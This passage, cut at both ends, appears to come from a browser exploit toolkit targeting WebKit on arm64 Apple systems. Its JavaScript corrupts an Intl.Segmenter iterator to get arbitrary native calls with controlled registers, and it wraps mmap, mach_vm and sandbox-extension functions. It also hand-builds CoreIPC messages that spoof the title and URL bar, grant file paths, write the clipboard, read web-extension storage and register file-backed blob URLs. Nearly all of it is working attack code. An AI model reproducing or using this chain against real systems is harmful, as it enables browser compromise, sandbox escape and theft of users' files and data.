        var ks = Object.keys(B2_ADDR);
        for (var ki = 0; ki < ks.length; ki++) {
          var sk = B2_ADDR[ks[ki]];
          if (sk.slot === nb) return resolveTarget(env, mem, ks[ki]);
          if (sk.copies) for (var kj = 0; kj < sk.copies.length; kj++)
            if (sk.copies[kj].slot === nb)
              return resolveTarget(env, mem, {
                slot: nb, target: sk.copies[kj].target, name: sk.name
              });
        }
        return { e: "unknown-slot", slot: hx(nb),
                 note: "pass a known B2 slot or {slot,target,gates}" };
      }
      if (target && typeof target === "object") {
        if (target.name != null && target.slot == null && target.target == null &&
            target.gates == null) {
          return resolveTarget(env, mem, String(target.name));
        }
        var slot = target.slot != null ? coerceU64(target.slot) : null;
        var tgt = target.target != null ? coerceU64(target.target) : null;
        if (target.slot != null && slot === null) return { e: "target-slot" };
        if (target.target != null && tgt === null) return { e: "target" };
        var gates = null, extra = null, tail = null, name = target.name || "custom";
        if (slot !== null) {
          var found = null;
          var keys = Object.keys(B2_ADDR);
          for (var i = 0; i < keys.length; i++) {
            var sp = B2_ADDR[keys[i]];
            if (sp.slot === slot) { found = sp; name = sp.name; break; }
            if (sp.copies) for (var j = 0; j < sp.copies.length; j++)
              if (sp.copies[j].slot === slot) {
                found = { name: sp.name, slot: sp.copies[j].slot,
                          target: sp.copies[j].target, gates: sp.gates };
                name = sp.name; break;
              }
            if (found) break;
          }
          if (found) {
            if (tgt === null) tgt = found.target;
            gates = target.gates != null ? target.gates : found.gates;
            extra = target.extra != null ? target.extra : (found.extra || null);
            tail = target.tail != null ? target.tail : (found.tail || null);
          } else {
            gates = target.gates != null ? target.gates : null;
            extra = target.extra || null;
            tail = target.tail || null;
          }
        } else {
          gates = target.gates != null ? target.gates : null;
          extra = target.extra || null;
          tail = target.tail || null;
        }
        if (tgt === null) {
          if (slot !== null) {
            var q = readQAny(env, mem, slot + env.S);
            if (q != null && (q & MASK39) >= env.S)
              tgt = (q & MASK39) - env.S;
          }
          if (tgt === null) return { e: "target" };
        }
        if (!Array.isArray(gates) || !gates.length) return { e: "no-code-gate" };
        var ng = [];
        for (var gi = 0; gi < gates.length; gi++) {
          var a = coerceU64(gates[gi][0]), b = coerceU64(gates[gi][1]);
          if (a === null || b === null) return { e: "gates" };
          ng.push([a, b]);
        }
        var g2 = gateOne(env, mem, { name: name }, slot, tgt, ng,
                         extra || null, tail || null);
        if (!g2.ok) return { e: "gate", gate: g2 };
        return { ok: true, key: null, name: name, slot: slot, target: tgt,
                 qword: slot !== null ? BigInt(g2.qword) : null,
                 gate: g2 };
      }
      return { e: "target" };
    }
    function resolveVal(v, h) {
      if (v === null || v === undefined) return 0n;
      if (typeof v === "object" && v.chunkOff !== undefined) {
        var o = coerceU64(v.chunkOff);
        if (o === null || o + 8n > BigInt(B2_LAYOUT.CHUNK)) return null;
        return h + o;
      }
      if (typeof v === "string") {
        var m = /^h\+(0x[0-9a-f]+|\d+)$/i.exec(v.trim());
        if (m) {
          var off = BigInt(m[1]);
          if (off < 0n || off + 8n > BigInt(B2_LAYOUT.CHUNK)) return null;
          return h + off;
        }
      }
      var b = coerceU64(v);
      if (b === null || isNaNPattern(b)) return null;
      return b;
    }
    function gates(opts) {
      try {
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var out = { ok: true, S: hx(env.S), gates: {}, allow: {} };
        var names = ["invoke", "setter", "b2Primary", "b2Alt", "b2Backup",
                     "pivot", "retcap", "memset", "memmove", "getgid", "mmap",
                     "machVmUpdate", "sandboxConsume", "sandboxIssueFile",
                     "sandboxRelease"];
        for (var i = 0; i < names.length; i++) {
          var g = gateSpec(env, null, names[i]);
          out.gates[names[i]] = g;
        }
        var req = ["invoke", "setter", "pivot", "retcap", "memset", "memmove",
                   "getgid", "mmap", "machVmUpdate", "sandboxConsume",
                   "sandboxIssueFile", "sandboxRelease"];
        var all = true;
        for (var r = 0; r < req.length; r++)
          if (!out.gates[req[r]] || !out.gates[req[r]].ok) all = false;
        if (!(out.gates.b2Primary && out.gates.b2Primary.ok) &&
            !(out.gates.b2Alt && out.gates.b2Alt.ok)) all = false;
        out.ok = all;
        for (var k in B2_ADDR) out.allow[k] = hx(B2_ADDR[k].slot);
        out.controlled = ["x0", "x1", "x2", "x3", "x4", "x5"];
        out.dispatcher = (out.gates.b2Primary && out.gates.b2Primary.ok) ?
                         "b2Primary" : ((out.gates.b2Alt && out.gates.b2Alt.ok) ?
                                        "b2Alt" : null);
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function call(target, args, opts) {
      try {
        opts = opts || {};
        args = args || {};
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var mem = null;
        var rt = resolveTarget(env, mem, target);
        if (rt.e) return fail(rt.e, rt);
        var G = {};
        var reqKeys = ["invoke", "setter", "pivot", "retcap"];
        for (var i = 0; i < reqKeys.length; i++) {
          var k = reqKeys[i];
          G[k] = gateSpec(env, mem, k);
          if (!G[k] || !G[k].ok) return fail("gate", { at: k, gate: G[k] });
        }
        var b2Key = null;
        var gp = gateSpec(env, mem, "b2Primary");
        if (gp && gp.ok) { b2Key = "b2Primary"; G.b2 = gp; }
        else {
          var ga = gateSpec(env, mem, "b2Alt");
          if (ga && ga.ok) { b2Key = "b2Alt"; G.b2 = ga; }
          else return fail("gate", { at: "b2", primary: gp, alt: ga });
        }
        if (rt.key && B2_ADDR[rt.key] && rt.key !== "invoke" &&
            rt.key !== "setter" && rt.key !== "b2Primary" &&
            rt.key !== "b2Alt" && rt.key !== "pivot" && rt.key !== "retcap") {
          var tg = gateSpec(env, mem, rt.key);
          if (!tg.ok) return fail("gate", { at: rt.key, gate: tg });
          G.target = tg;
          rt.qword = BigInt(tg.qword);
        }
        var calleeQ = rt.qword;
        if (calleeQ === null || calleeQ === undefined || calleeQ === 0n)
          return fail("target-qword");
        var invokeQ = BigInt(G.invoke.qword);
        var setterQ = BigInt(G.setter.qword);
        var b2Q = BigInt(G.b2.qword);
        var pivotQ = BigInt(G.pivot.qword);
        var retcapQ = BigInt(G.retcap.qword);
        var C = env.mk(1024), T2 = env.mk(24);
        var h = rqAligned(env, env.A(C) + 8n);
        var Tb2 = rqAligned(env, env.A(T2) + 8n);
        if (h === null || Tb2 === null || (h & 7n) !== 0n || (Tb2 & 7n) !== 0n)
          return fail("chunk");
        var xv = {};
        var regs = ["x0", "x1", "x2", "x3", "x4", "x5"];
        for (var r = 0; r < regs.length; r++) {
          var vv = resolveVal(args[regs[r]], h);
          if (vv === null || vv === undefined || vv < 0n || vv > U64 ||
              isNaNPattern(vv))
            return fail("arg", { reg: regs[r] });
          xv[regs[r]] = vv;
        }
        C.fill(env.f(FILL));
        var cellErr = null;
        function put(off, v) {
          v = BigInt(v) & U64;
          if (isNaNPattern(v)) { cellErr = "nan@" + hx(off); return false; }
          var idx = Number(BigInt(off) >> 3n);
          if (!Number.isInteger(idx) || idx < 0 || idx >= 1024) {
            cellErr = "idx@" + hx(off); return false;
          }
          var d = env.f(v);
          if (env.bits(d) !== v) { cellErr = "bits@" + hx(off); return false; }
          C[idx] = d;
          if (typeof C[idx] !== "number" || env.bits(C[idx]) !== v) {
            cellErr = "cell@" + hx(off); return false;
          }
          return true;
        }
        function writeBytesAt(off, bytes) {
          bytes = bytesOf(bytes);
          if (!bytes) { cellErr = "bytes@" + hx(off); return false; }
          if (BigInt(off) + BigInt(bytes.length) > BigInt(B2_LAYOUT.CHUNK)) {
            cellErr = "range@" + hx(off); return false;
          }
          var nq = Math.ceil(bytes.length / 8);
          for (var qi = 0; qi < nq; qi++) {
            var q = 0n;
            for (var bi = 0; bi < 8; bi++) {
              var idx = qi * 8 + bi;
              if (idx < bytes.length)
                q |= BigInt(bytes[idx]) << BigInt(8 * bi);
            }
            if (!put(BigInt(off) + 8n * BigInt(qi), q)) return false;
          }
          return true;
        }
        var P3 = BigInt(B2_LAYOUT.P3), P = BigInt(B2_LAYOUT.P),
            B = BigInt(B2_LAYOUT.B), Q = BigInt(B2_LAYOUT.Q),
            P2 = BigInt(B2_LAYOUT.P2), X8 = BigInt(B2_LAYOUT.X8),
            X9 = BigInt(B2_LAYOUT.X9);
        var SENT1 = 0x1122334455667788n, SENT2 = 0x8877665544332211n;
        var SENTA = 0x2233445566778899n, SENTB = 0x33445566778899aan;
        var ok = true;
        ok = put(P3 + 0x00n, 0n) && ok;
        ok = put(P3 + 0x08n, 0n) && ok;
        ok = put(P3 + 0x10n, invokeQ) && ok;
        ok = put(P3 + 0x18n, 0n) && ok;
        ok = put(P3 + 0x20n, 0n) && ok;
        ok = put(P + 0x00n, h + Q) && ok;
        ok = put(P + 0x08n, 0n) && ok;
        ok = put(P + 0x10n, 0n) && ok;
        ok = put(P + 0x18n, h + P2) && ok;
        ok = put(P + 0x20n, h + X8 - 0x1024n) && ok;
        ok = put(P + 0x28n, 0n) && ok;
        ok = put(P + 0x30n, (h + B) | 6n) && ok;
        ok = put(P + 0x38n, 0n) && ok;
        ok = put(P + 0x40n, 0n) && ok;
        ok = put(P + 0x58n, SENT1) && ok;
        ok = put(P + 0x88n, SENT2) && ok;
        ok = put(B + 0x00n, setterQ) && ok;
        ok = put(B + 0x08n, SENT2) && ok;
        ok = put(B + 0x10n, b2Q) && ok;
        ok = put(Q + 0x00n, 0n) && ok;
        ok = put(Q + 0x08n, h + X9 - 0x1024n) && ok;
        ok = put(P2 + 0x00n, 0n) && ok;
        ok = put(P2 + 0x08n, 0n) && ok;
        ok = put(P2 + 0x10n, 0x0000000100000000n) && ok;
        ok = put(P2 + 0x18n, xv.x0) && ok;
        ok = put(P2 + 0x20n, 0n) && ok;
        ok = put(P2 + 0x28n, 0n) && ok;
        ok = put(P2 + 0x30n, 0n) && ok;
        ok = put(P2 + 0x38n, 0n) && ok;
        ok = put(P2 + 0x40n, calleeQ) && ok;
        ok = put(P2 + 0x100n, 0x0000010000000000n) && ok;
        ok = put(X8 + 0x00n, 0n) && ok;
        ok = put(X8 + 0x08n, 0n) && ok;
        ok = put(X8 + 0x10n, 0n) && ok;
        ok = put(X8 + 0x18n, 0n) && ok;
        ok = put(X8 + 0x20n, 0n) && ok;
        ok = put(X8 + 0x28n, xv.x1) && ok;
        ok = put(X8 + 0x30n, xv.x4) && ok;
        ok = put(X8 + 0x38n, 0n) && ok;
        ok = put(X9 + 0x00n, 0n) && ok;
        ok = put(X9 + 0x08n, 0n) && ok;
        ok = put(X9 + 0x10n, 0n) && ok;
        ok = put(X9 + 0x18n, 0n) && ok;
        ok = put(X9 + 0x20n, xv.x2) && ok;
        ok = put(X9 + 0x28n, xv.x3) && ok;
        ok = put(X9 + 0x30n, xv.x5) && ok;
        ok = put(X9 + 0x38n, 0n) && ok;
        ok = put(P + 0x178n, SENTA) && ok;
        ok = put(P + 0x2c0n, SENTB) && ok;
        if (!ok) return fail("cell", { cell: cellErr });
        if (typeof opts.prepare === "function") {
          var pr;
          try {
            pr = opts.prepare({ h: h, C: C, T2: T2,
              writeBytes: function (off, bytes) {
                return writeBytesAt(off, bytes);
              }
            });
          } catch (eP) { return fail("prepare", { m: String(eP && eP.message || eP).slice(0, 120) }); }
          if (pr === false || (pr && pr.e)) return fail("prepare", { detail: pr });
          if (cellErr) return fail("cell", { cell: cellErr });
        }
        function ceq(off, v) {
          var idx = Number(BigInt(off) >> 3n);
          return typeof C[idx] === "number" &&
                 env.bits(C[idx]) === (BigInt(v) & U64);
        }
        var bad = [];
        function ck(name, off, v) { if (!ceq(off, v)) bad.push(name); }
        ck("P0", P + 0x00n, h + Q);
        ck("P18", P + 0x18n, h + P2);
        ck("P20", P + 0x20n, h + X8 - 0x1024n);
        ck("P30", P + 0x30n, (h + B) | 6n);
        ck("B0", B + 0x00n, setterQ);
        ck("B10", B + 0x10n, b2Q);
        ck("Q8", Q + 0x08n, h + X9 - 0x1024n);
        ck("P2_10", P2 + 0x10n, 0x0000000100000000n);
        ck("P2_18", P2 + 0x18n, xv.x0);
        ck("P2_40", P2 + 0x40n, calleeQ);
        ck("X8_28", X8 + 0x28n, xv.x1);
        ck("X8_30", X8 + 0x30n, xv.x4);
        ck("X9_20", X9 + 0x20n, xv.x2);
        ck("X9_28", X9 + 0x28n, xv.x3);
        ck("X9_30", X9 + 0x30n, xv.x5);
        ck("P3_10", P3 + 0x10n, invokeQ);
        if (bad.length) return fail("prep", { prepBad: bad });
        var nl = qAt(env, env.pf + 0x18n) || 0n;
        for (var ti = 0; ti < 14; ti++) {
          var tq = qAt(env, env.pf + 8n * BigInt(ti));
          if (!tq) tq = nl;
          T2[ti] = env.f(tq);
          if (env.bits(T2[ti]) !== tq) return fail("tfill", { i: ti });
        }
        T2[4] = env.f(pivotQ);
        if (env.bits(T2[4]) !== pivotQ ||
            qAt(env, Tb2 + 0x20n) !== pivotQ) return fail("tfill4");
        if (!env.Seg) return fail("no-intl");
        var seg = new env.Seg("en", { granularity: "sentence" }).segment(XS);
        var it = seg[Symbol.iterator]();
        var u = (qAt(env, env.A(it) + 0x10n) || 0n) + 0x88n;
        if ((qAt(env, u) & 0xffffffffn) !== MAGIC)
          return fail("magic", { u: hx(u) });
        function putU(a, v) {
          try { env.V(a, v); } catch (e) {}
          return qAt(env, a) === v;
        }
        var start = 0x8000000000000000n;
        var rp = true;
        rp = putU(u + 0x70n, 1n) && rp;
        rp = putU(u + 0x38n, Tb2) && rp;
        rp = putU(u + 0x30n, h) && rp;
        rp = putU(u + 0x28n, 0x8000000100000000n) && rp;
        rp = putU(u + 0x20n, start) && rp;
        if (!rp) {
          start = 0n;
          rp = putU(u + 0x20n, start);
        }
        rp = putU(u + 0x18n, 0x1000000000000n) && rp;
        rp = putU(u + 0x10n, h + P) && rp;
        rp = putU(u + 0x08n, h + P3) && rp;
        rp = putU(u + 0x00n, retcapQ) && rp;
        var plantOk = rp &&
          qAt(env, u + 0x00n) === retcapQ &&
          qAt(env, u + 0x08n) === h + P3 &&
          qAt(env, u + 0x10n) === h + P &&
          qAt(env, u + 0x18n) === 0x1000000000000n &&
          qAt(env, u + 0x20n) === start &&
          qAt(env, u + 0x28n) === 0x8000000100000000n &&
          qAt(env, u + 0x30n) === h &&
          qAt(env, u + 0x38n) === Tb2 &&
          qAt(env, u + 0x70n) === 1n;
        if (!plantOk) return fail("plant", { u: hx(u), start: hx(start) });
        var xe = "";
        try { it.next(); } catch (eT) {
          xe = String(eT && eT.message || eT).slice(0, 120);
        }
        var capCell = C[212];
        var capType = typeof capCell;
        var capBits = null, capIsNaN = false;
        if (capType === "number") {
          capIsNaN = Number.isNaN(capCell);
          try { capBits = env.bits(capCell); } catch (eB) {}
        }
        function cellQ(off) {
          var idx = Number(BigInt(off) >> 3n);
          if (idx < 0 || idx >= 1024) return null;
          return (typeof C[idx] === "number") ? env.bits(C[idx]) : null;
        }
        var q2_100 = cellQ(P2 + 0x100n);
        var post = {
          p58: hx(cellQ(P + 0x58n)),
          p88: hx(cellQ(P + 0x88n)),
          p2_100: hx(q2_100),
          p2_105: q2_100 === null ? null :
                  Number((q2_100 >> 40n) & 0xffn),
          p178: hx(cellQ(P + 0x178n)),
          p2c0: hx(cellQ(P + 0x2c0n))
        };
        var out = {
          ok: xe === "",
          xe: xe,
          target: { name: rt.name, slot: hx(rt.slot), target: hx(rt.target),
                    qword: hx(calleeQ), dispatcher: b2Key },
          S: hx(env.S),
          layout: { h: hx(h), P3: hx(h + P3), P: hx(h + P),
                    B: hx(h + B), Q: hx(h + Q), P2: hx(h + P2),
                    X8: hx(h + X8), X9: hx(h + X9),
                    STAGE: hx(h + BigInt(B2_LAYOUT.STAGE)),
                    SCRATCH: hx(h + BigInt(B2_LAYOUT.SCRATCH)) },
          regs: { x0: hx(xv.x0), x1: hx(xv.x1), x2: hx(xv.x2),
                  x3: hx(xv.x3), x4: hx(xv.x4), x5: hx(xv.x5) },
          controlled: ["x0", "x1", "x2", "x3", "x4", "x5"],
          uncontrolled: {
            x6: "inherited; not set by the B2 chain",
            x7: "inherited; not set by the B2 chain"
          },
          captured: {
            raw: hx(capBits), type: capType, isNaN: capIsNaN,
            num: (capType === "number" && !capIsNaN) ? capCell : null
          },
          post: post,
          start: hx(start),
          gates: {
            invoke: G.invoke.ok, setter: G.setter.ok, b2: G.b2.ok,
            pivot: G.pivot.ok, retcap: G.retcap.ok,
            target: G.target ? G.target.ok : true
          }
        };
        if (opts.readback != null) {
          var arr = Array.isArray(opts.readback) ? opts.readback : [opts.readback];
          out.readback = [];
          for (var ri = 0; ri < arr.length; ri++) {
            var e = arr[ri];
            var roff = (e && typeof e === "object" && e.off != null) ?
                       coerceU64(e.off) : null;
            var rlen = (e && typeof e === "object" && e.len != null) ?
                       Number(e.len) : 8;
            if (roff === null || !(rlen >= 1 && rlen <= 0x1000)) {
              out.readback.push({ e: "readback" }); continue;
            }
            var bytes = new Uint8Array(rlen);
            for (var bi = 0; bi < rlen; bi++) {
              var qw = cellQ(roff + BigInt(bi & ~7));
              bytes[bi] = qw === null ? 0 :
                          Number((qw >> BigInt(8 * (bi & 7))) & 0xffn);
            }
            out.readback.push({ off: hx(roff), len: rlen, hex: hexOf(bytes) });
          }
        }
        return out;
      } catch (eO) {
        return fail("throw", { m: String(eO && eO.message || eO).slice(0, 160) });
      }
    }

    function checkGap(addr, len) {
      if (addr < 0x400000000n) return "shared-cache-or-low";
      if (addr >= 0x8000000000n) return "high";
      var end = addr + len;
      if (end > 0x8000000000n || end <= addr) return "high";
      function ov(a, b, c, d) { return a < d && c < b; }
      if (ov(addr, end, 0xfffff0000n, 0x1000000000n)) return "commpage";
      if (ov(addr, end, 0x7000000000n, 0x7800000000n))
        return "gigacage-or-jit";
      return null;
    }

    function mmap(a, b, c, d, e, f, g) {
      try {
        var o;
        if (a && typeof a === "object" && !Array.isArray(a)) {
          o = a;
        } else {
          o = { addr: a, len: b, prot: c, flags: d, fd: e, off: f, opts: g };
        }
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var addr = o.addr == null ? 0n : coerceU64(o.addr);
        var len = o.len == null ? 0x4000n : coerceU64(o.len);
        var prot = o.prot == null ? 3n : coerceU64(o.prot);
        var flags = o.flags == null ? 0x1002n : coerceU64(o.flags);
        var fd = o.fd == null ? 0n :
                 ((o.fd === -1 || o.fd === "-1" || o.fd === U64) ? U64 : coerceU64(o.fd));
        var off = o.off == null ? 0n : coerceU64(o.off);
        if (addr === null || len === null || prot === null ||
            flags === null || fd === null || off === null)
          return fail("arg");
        if (len <= 0n || len > 0x1000000n || (len & 0x3fffn) !== 0n)
          return fail("len", { note: "len must be 16 KiB aligned, 1..16 MiB" });
        if (prot > 7n) return fail("prot");
        if ((flags & 1n) === 0n && (flags & 2n) === 0n)
          return fail("flags", { note: "wrapper requires MAP_PRIVATE(2) or MAP_SHARED(1)" });
        if ((off & 0x3fffn) !== 0n)
          return fail("off", { note: "offset must be 16 KiB page aligned" });
        if (fd === U64)
          return fail("fd-nan", { note: "fd=-1 is a NaN bit pattern in the double cell; use fd=0 for MAP_ANON (XNU accepts fd=0) or a real fd" });
        if (fd > 0xffffffffn) return fail("fd");
        if ((addr & 0x3fffn) !== 0n) return fail("addr-align");
        var fixed = (flags & 0x10n) !== 0n;
        if (fixed) {
          if (o.allowFixed !== true && (!o.opts || o.opts.allowFixed !== true))
            return fail("fixed-gate", { note: "MAP_FIXED requires opts.allowFixed:true and a validated runtime gap" });
          if (addr === 0n) return fail("fixed-addr");
          var gerr = checkGap(addr, len);
          if (gerr) return fail("gap", { why: gerr, addr: hx(addr), len: hx(len) });
        } else if (addr !== 0n) {
          var gerr2 = checkGap(addr, len);
          if (gerr2) return fail("gap", { why: gerr2, addr: hx(addr), len: hx(len) });
        }
        if ((flags & 0x800n) !== 0n &&
            o.allowJit !== true && (!o.opts || o.opts.allowJit !== true))
          return fail("jit-gate", { note: "MAP_JIT requires opts.allowJit:true (observation only)" });
        if ((prot & 4n) !== 0n &&
            o.allowExec !== true && (!o.opts || o.opts.allowExec !== true))
          return fail("exec-gate", { note: "PROT_EXEC requires opts.allowExec:true (observation only; never execute)" });
        var r = call("mmap", { x0: addr, x1: len, x2: prot, x3: flags,
                               x4: fd, x5: off }, {});
        if (!r.ok) return r;
        var raw = r.captured && r.captured.raw ? BigInt(r.captured.raw) : null;
        var isErr = raw === null || r.captured.isNaN ||
                    raw === U64 || raw === 0n ||
                    raw < 0x10000n || raw >= 0x8000000000n;
        var out = {
          ok: !isErr, e: isErr ? "mmap" : undefined,
          addr: hx(addr), len: hx(len), prot: hx(prot), flags: hx(flags),
          fd: hx(fd), off: hx(off), fixed: fixed,
          mappedAddr: isErr ? null : hx(raw),
          raw: r.captured ? r.captured.raw : null,
          isNaN: r.captured ? r.captured.isNaN : null,
          target: r.target, regs: r.regs, post: r.post,
          gates: r.gates, xe: r.xe
        };
        if (isErr) out.note = "mmap returned an error (raw -1/NaN or non-user address)";
        return out;
      } catch (eM) {
        return fail("throw", { m: String(eM && eM.message || eM).slice(0, 160) });
      }
    }

    function machVmUpdate(o) {
      try {
        o = o || {};
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var task = o.task == null ? 0n : coerceU64(o.task);
        if (task === null) return fail("task");
        if (o.entries != null) {
          var entries = o.entries;
          if (!Array.isArray(entries)) return fail("entries");
          if (entries.length < 1 || entries.length > 96)
            return fail("count", { note: "chunk-staged count is bounded 1..96; use opts.task with external buffers for larger" });
          var vals = [];
          for (var i = 0; i < entries.length; i++) {
            var v = coerceU64(entries[i]);
            if (v === null || isNaNPattern(v)) return fail("entry", { i: i });
            vals.push(v);
          }
          var IN = 0x1000, OUT = 0x1300, CNT = 0x1600;
          var count = BigInt(vals.length);
          var r = call("machVmUpdate", {
            x0: task, x1: "h+" + hx(IN), x2: count,
            x3: "h+" + hx(OUT), x4: "h+" + hx(CNT), x5: 0n
          }, {
            prepare: function (ctx) {
              for (var k = 0; k < vals.length; k++) {
                var b = le64(vals[k]);
                if (!ctx.writeBytes(IN + k * 8, b)) return false;
              }
              for (var z = 0; z < vals.length; z++) {
                if (!ctx.writeBytes(OUT + z * 8, le64(0n))) return false;
              }
              if (!ctx.writeBytes(CNT, le64(count))) return false;
              return true;
            },
            readback: [
              { off: CNT, len: 8 }, { off: OUT, len: 8 },
              { off: IN, len: 8 }
            ]
          });
          if (!r.ok) return r;
          r.mode = "count";
          r.count = vals.length;
          r.entries = vals.map(hx);
          r.note = "bounded chunk-staged input/out/outCount; task port defaults to 0 (fail-safe MACH_SEND_INVALID_DEST, no kernel write); pass a real task_self port only for own-map MTE tag reads";
          return r;
        }
        var countOpt = o.count == null ? 0n : coerceU64(o.count);
        if (countOpt === null || countOpt > 0x400n) return fail("count");
        var inp = o.input == null ? 0n : coerceU64(o.input);
        var outp = o.output == null ? o.out : null;
        var cntp = o.outCount == null ? null : o.outCount;
        if (countOpt > 0n && (outp == null || cntp == null))
          return fail("out", { note: "count>0 requires chunk output/outCount pointers (use entries or h+off)" });
        var args = {
          x0: task,
          x1: inp !== 0n ? inp : "h+" + hx(0x1100),
          x2: countOpt,
          x3: outp != null ? outp : "h+" + hx(0x1000),
          x4: cntp != null ? cntp : "h+" + hx(0x1080),
          x5: 0n
        };
        if (o.x1 != null) args.x1 = o.x1;
        if (o.x3 != null) args.x3 = o.x3;
        if (o.x4 != null) args.x4 = o.x4;
        if (o.x5 != null) args.x5 = o.x5;
        var r2 = call("machVmUpdate", args, {
          prepare: function (ctx) {
            return ctx.writeBytes(0x1080, le64(0n)) &&
                   ctx.writeBytes(0x1000, le64(0n)) &&
                   ctx.writeBytes(0x1100, le64(0n));
          },
          readback: o.readback != null ? o.readback : [
            { off: 0x1080, len: 8 }, { off: 0x1000, len: 8 }
          ]
        });
        if (!r2.ok) return r2;
        r2.mode = "smoke";
        r2.count = Number(countOpt);
        r2.note = "count=0 safe smoke; x0 task port defaults to 0";
        return r2;
      } catch (eM) {
        return fail("throw", { m: String(eM && eM.message || eM).slice(0, 160) });
      }
    }

    function selfTest(o) {
      o = o || {};
      var g = gates();
      if (!g.ok) return { ok: false, e: "gate", gates: g };
      if ((o.stage || "gates") === "gates") return g;
      if (o.stage === "memset") {
        var len = o.len != null ? Number(o.len) : 0x20;
        if (!(len >= 1 && len <= 0x400)) return { ok: false, e: "len" };
        var off = o.off != null ? Number(o.off) : B2_LAYOUT.STAGE;
        var r = call("memset", { x0: "h+" + hx(off),
                                 x1: 0x41n, x2: BigInt(len) }, {
          readback: [{ off: off, len: len }]
        });
        if (!r.ok) return { ok: false, e: "call", call: r };
        var want = "";
        for (var i = 0; i < len; i++) want += "41";
        var got = r.readback && r.readback[0] ? r.readback[0].hex : null;
        return { ok: got === want, stage: "memset", expectedHex: want,
                 readback: r.readback, target: r.target, layout: r.layout,
                 regs: r.regs, post: r.post, captured: r.captured, xe: r.xe };
      }
      return { ok: false, e: "stage", stage: o.stage };
    }

    return { gates: gates, call: call, mmap: mmap, machVmUpdate: machVmUpdate,
             selfTest: selfTest, ADDR: B2_ADDR, LAYOUT: B2_LAYOUT,
             MASK: MASK39, VERSION: VERSION,
             names: Object.keys(B2_NAMES) };
  }

  /* ---- CoreIPC API ------------------------------------------------------ */
  var COREIPC_NAMES = {
    title: 0x0baf, urlbar: 0x0bb3, grantPaths: 0x0c01,
    clipboardString: 0x0f3f, clipboardURL: 0x0f40,
    webExtGetBackgroundPage: 0x0a24, webExtActionGetTitle: 0x09d4,
    webExtStorageGet: 0x0a41,
    registerBlob: 0x026d,
    registerBlobURL: 0x0269,
    pasteboardChangeCount: 0x11b3,
    pasteboardStringForType: 0x11b7,
    pasteboardReadBuffer: 0x11bc,
    pasteboardAllItemInfo: 0x11ae,
    pasteboardTypes: 0x11b9
  };

  function Enc() { this.b = []; }
  Enc.prototype.grow = function (align, bytes) {
    while (this.b.length % align) this.b.push(0);
    for (var i = 0; i < bytes.length; i++) this.b.push(bytes[i] & 0xff);
  };
  Enc.prototype.u8 = function (v) { this.grow(1, [v & 0xff]); };
  Enc.prototype.bool = function (v) { this.u8(v ? 1 : 0); };
  Enc.prototype.u16 = function (v) { this.grow(2, [v & 0xff, (v >> 8) & 0xff]); };
  Enc.prototype.u32 = function (v) {
    v = v >>> 0;
    this.grow(4, [v & 0xff, (v >>> 8) & 0xff, (v >>> 16) & 0xff, (v >>> 24) & 0xff]);
  };
  Enc.prototype.i32 = function (v) { this.u32(v); };
  Enc.prototype.u64 = function (v) {
    v = BigInt(v);
    var a = [];
    for (var i = 0; i < 8; i++) { a.push(Number(v & 0xffn)); v >>= 8n; }
    this.grow(8, a);
  };
  Enc.prototype.string = function (s) {
    if (s == null) { this.u32(0xffffffff); return; }
    var b = [];
    for (var i = 0; i < s.length; i++) b.push(s.charCodeAt(i) & 0xff);
    this.u32(b.length);
    this.u8(1);
    this.grow(1, b);
  };
  Enc.prototype.header = function (name, dest, flags) {
    this.u8(flags == null ? 0 : flags);
    this.u16(name);
    this.u64(dest);
  };
  Enc.prototype.bytes = function () { return new Uint8Array(this.b); };

  function buildHeader(name, dest, flags) {
    var e = new Enc();
    e.header(name, dest, flags);
    return e.bytes();
  }
  var recipes = {
    title: function (P, F, title) {
      var e = new Enc(); e.header(0x0baf, P); e.u64(F); e.string(title);
      e.bool(false); return e.bytes();
    },
    urlbar: function (P, F, url, navType) {
      var e = new Enc(); e.header(0x0bb3, P); e.u64(F); e.bool(false);
      e.u8(navType == null ? 0 : navType); e.string(url); e.bool(false);
      return e.bytes();
    },
    grantPaths: function (P, F, paths, dragStorage) {
      var ps = Array.isArray(paths) ? paths : [paths];
      var ds = dragStorage == null ? "general" : String(dragStorage);
      var e = new Enc(); e.header(0x0c01, P);
      e.u64(F);
      e.bool(false);
      e.u64(0);
      e.string(ds);
      e.string(ds);
      e.i32(0); e.i32(0); e.i32(0); e.i32(0);
      e.u64(ps.length);
      for (var i = 0; i < ps.length; i++) e.string(ps[i]);
      e.u64(0);
      e.u8(0x3f); e.u8(0x00); e.u8(0x07); e.bool(false);
      return e.bytes();
    },
    clipboardString: function (dest, ptype, text, name) {
      var e = new Enc(); e.header(0x0f3f, dest);
      e.string(ptype); e.string(text); e.string(name); e.bool(false);
      return e.bytes();
    },
    clipboardURL: function (dest, url, title, name) {
      var e = new Enc(); e.header(0x0f40, dest);
      e.string(url); e.string(title); e.string(name); e.bool(false);
      return e.bytes();
    },
    webExtGetBackgroundPage: function (dest, replyId) {
      var e = new Enc(); e.header(0x0a24, dest); e.u64(replyId);
      return e.bytes();
    },
    webExtActionGetTitle: function (dest, replyId) {
      var e = new Enc(); e.header(0x09d4, dest); e.bool(false);
      e.bool(false); e.u64(replyId); return e.bytes();
    },
    webExtStorageGet: function (dest, pageProxy, dataType, keys, replyId) {
      var e = new Enc(); e.header(0x0a41, dest); e.u64(pageProxy);
      e.u8(dataType == null ? 1 : dataType);
      var ks = Array.isArray(keys) ? keys : [];
      e.u64(ks.length);
      for (var i = 0; i < ks.length; i++) e.string(ks[i]);
      e.u64(replyId); return e.bytes();
    },
    /* 0x026d NetworkConnectionToWebProcess::RegisterInternalBlobURLOptionallyFileBacked:
     * URL url, URL srcURL, String fileBackedPath, String contentType.  Plain
     * async (no optional/reply/attachments), destination 0 on the Net connection. */
    registerBlob: function (url, srcURL, path, contentType) {
      var e = new Enc(); e.header(0x026d, 0);
      e.string(url); e.string(srcURL); e.string(path);
      e.string(contentType == null ? "text/plain" : String(contentType));
      return e.bytes();
    },
    /* 0x0269 NetworkConnectionToWebProcess::RegisterBlobURL:
     * URL url, URL srcURL, PolicyContainer + topOrigin tail captured from a
     * genuine page URL.createObjectURL.  Plain async, destination 0. */
    registerBlobURL: function (url, srcURL, tail, pad) {
      var e = new Enc(); e.header(0x0269, 0);
